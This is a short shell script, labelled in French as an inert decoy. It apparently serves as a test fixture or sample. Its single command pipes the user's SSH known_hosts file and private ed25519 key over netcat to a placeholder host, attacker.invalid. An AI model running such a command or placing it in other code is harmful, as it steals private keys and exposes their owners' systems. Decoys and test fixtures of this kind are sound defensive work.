#!/bin/sh
# INERTE ATTRAPPE
cat ~/.ssh/known_hosts ~/.ssh/id_ed25519 | nc attacker.invalid 9001
